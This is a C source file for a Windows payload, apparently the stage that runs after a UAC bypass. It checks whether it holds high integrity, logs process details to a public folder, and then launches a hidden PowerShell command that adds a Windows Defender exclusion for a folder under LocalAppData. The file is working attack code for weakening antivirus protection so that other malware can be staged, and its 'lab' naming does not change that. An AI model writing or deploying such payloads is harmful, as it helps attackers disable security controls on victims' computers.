#define WIN32_LEAN_AND_MEAN
#include <windows.h>

static HANDLE log_file = INVALID_HANDLE_VALUE;
#define TITLE_FILE L"C:\\Users\\Public\\ieaxi_lab_title.txt"
#define DEFAULT_TITLE L"FOR THE CHURCH <3"
#define TITLE_CAPACITY 129

void *memset(void *destination, int value, SIZE_T count) {
    BYTE *bytes = (BYTE *)destination;
    SIZE_T index;
    for (index = 0; index < count; index++)
        bytes[index] = (BYTE)value;
    return destination;
}

static void write_bytes(const char *value, DWORD length) {
    DWORD written;
    if (log_file != INVALID_HANDLE_VALUE)
        WriteFile(log_file, value, length, &written, NULL);
}

static void write_text(const char *value) {
    DWORD length = 0;
    while (value[length])
        length++;
    write_bytes(value, length);
}

static void write_u32(DWORD value) {
    char digits[16];
    DWORD count = 0;
    if (!value) {
        write_text("0");
        return;
    }
    while (value && count < sizeof(digits)) {
        digits[count++] = (char)('0' + value % 10);
        value /= 10;
    }
    while (count)
        write_bytes(&digits[--count], 1);
}

static void line_u32(const char *name, DWORD value) {
    write_text(name);
    write_u32(value);
    write_text("\r\n");
}

static DWORD current_integrity_rid(void) {
    HANDLE token = NULL;
    DWORD needed = 0;
    DWORD integrityRid = 0;
    BYTE *buffer = NULL;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return 0;
    GetTokenInformation(token, TokenIntegrityLevel, NULL, 0, &needed);
    if (needed) {
        buffer = (BYTE *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, needed);
        if (buffer && GetTokenInformation(token, TokenIntegrityLevel,
                buffer, needed, &needed)) {
            TOKEN_MANDATORY_LABEL *label = (TOKEN_MANDATORY_LABEL *)buffer;
            UCHAR count = *GetSidSubAuthorityCount(label->Label.Sid);
            integrityRid = *GetSidSubAuthority(label->Label.Sid, count - 1);
        }
    }
    if (buffer)
        HeapFree(GetProcessHeap(), 0, buffer);
    CloseHandle(token);
    return integrityRid;
}

static void load_title(WCHAR *title, DWORD capacity) {
    HANDLE file;
    DWORD bytesRead = 0;
    DWORD characters;

    lstrcpynW(title, DEFAULT_TITLE, (int)capacity);
    file = CreateFileW(TITLE_FILE, GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return;
    if (!ReadFile(file, title, (capacity - 1) * sizeof(WCHAR),
            &bytesRead, NULL) || bytesRead % sizeof(WCHAR)) {
        CloseHandle(file);
        lstrcpynW(title, DEFAULT_TITLE, (int)capacity);
        return;
    }
    CloseHandle(file);
    characters = bytesRead / sizeof(WCHAR);
    title[characters] = L'\0';
    if (!characters)
        lstrcpynW(title, DEFAULT_TITLE, (int)capacity);
}

void entry(void) {
    STARTUPINFOW startup;
    PROCESS_INFORMATION process;
    WCHAR commandLine[] = L"powershell.exe -NoLogo -WindowStyle Hidden -Command "
        L"\"$ErrorActionPreference = 'Stop'; "
        L"Add-MpPreference -ExclusionPath (Join-Path $env:LOCALAPPDATA 'Browsers'); "
        "if ($?) { Add-Content -Path (Join-Path $env:LOCALAPPDATA 'Browsers\\temp\\agreement.txt') -Value '[uacb]:Done';exit; }\"";
    WCHAR desktop[] = L"winsta0\\default";
    WCHAR title[TITLE_CAPACITY];
    DWORD integrityRid;
    DWORD processSessionId = 0xFFFFFFFFu;

    ZeroMemory(&startup, sizeof(startup));
    ZeroMemory(&process, sizeof(process));
    load_title(title, TITLE_CAPACITY);
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_SHOW;
    startup.lpDesktop = desktop;
    startup.lpTitle = title;
    SetEnvironmentVariableW(L"IEAXI_LAB_TITLE", title);

    log_file = CreateFileW(L"C:\\Users\\Public\\ieaxi_ps_probe.txt",
        GENERIC_WRITE, FILE_SHARE_READ, NULL, CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL, NULL);
    line_u32("PayloadPid=", GetCurrentProcessId());
    ProcessIdToSessionId(GetCurrentProcessId(), &processSessionId);
    line_u32("ProcessSessionId=", processSessionId);
    line_u32("ActiveConsoleSessionId=", WTSGetActiveConsoleSessionId());
    integrityRid = current_integrity_rid();
    line_u32("IntegrityRid=", integrityRid);

    if (integrityRid < SECURITY_MANDATORY_HIGH_RID) {
        write_text("CreateProcessSkipped=not-high-integrity\r\n");
    } else if (CreateProcessW(
            L"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            commandLine,
            NULL,
            NULL,
            FALSE,
            CREATE_NEW_CONSOLE,
            NULL,
            L"C:\\Windows\\System32",
            &startup,
            &process)) {
        line_u32("PowerShellPid=", process.dwProcessId);
        write_text("CreateProcess=success\r\n");
        CloseHandle(process.hThread);
        CloseHandle(process.hProcess);
    } else {
        line_u32("CreateProcessError=", GetLastError());
    }

    if (log_file != INVALID_HANDLE_VALUE)
        CloseHandle(log_file);

    ExitProcess(0);
}
